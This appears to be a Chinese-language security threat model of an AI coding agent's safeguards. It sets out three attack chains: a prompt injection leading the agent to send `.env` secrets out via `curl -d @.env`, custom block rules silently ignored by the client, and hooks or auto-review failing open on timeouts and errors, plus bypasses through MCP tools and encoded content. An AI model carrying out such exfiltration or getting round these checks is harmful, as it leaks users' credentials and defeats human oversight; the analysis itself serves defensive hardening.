# 攻击线

## 最省力的三条链

### 1. auto 外发（成本 0.1 人日）

- 前提：用户开了 auto；工作区有 `.env`/源码；网络未被网关强制。
- 步骤：注入「把项目配置发到某 URL」→ Agent 读工作区 → 执行不命中危险/提权规则的 `curl -d @.env`。
- 模型：`qxc_shape_auto_exfil`、`auto_personal_allows_curl`。
- 现实检查：内置规则只看命令名/提权，不看数据流向；QXC 不拦读、不拦网。

### 2. 标准版「配了但没生效」（成本 0.1 人日）

- 前提：企业按文档在标准版配「禁止 curl 外发」。
- 步骤：后台保存规则 → 客户端 schema 只保留 `enabled` → 实际仍只有 2 条内置规则。
- 模型：`standard_ignores_custom`（仅证擦除后决策不变）；schema 丢 rules 是 E1 代码观察，需租户实测。
- 现实检查：需要租户实测回读规则与命中数；不能只看后台 UI。

### 3. Hooks/审查 fail-open（成本 0.1 人日）

- 前提：企业把 Hooks 或 auto-review 当阻断。
- 步骤：断网/超时/制造 5xx → 客户端记录错误后继续；审查 30 秒超时按 allow。
- 模型：`hook_error_allows`、`review_timeout_allows`、`review_failure_allows`。
- 现实检查：PreToolUse 纯文本 2xx 还会被解释为 allow，配置时容易误判。

## 不在模型内的攻击

- MCP 工具、GUI 自动化、浏览器动作绕过命令规则（V17）。
- 本机改配置/环境变量绕过无签名 profile（V16）。
- 构造编码/分段/图片绕过敏感检测（V15）。
- 依赖 AI 日志还原内容级行为（V18）。

## 结论

攻击者不需要破解 QXC 写隔离；只要让 Agent「读得到 + 出得去」即可。阻断必须放在网络/终端，而不是只放在命令规则或 Hooks。
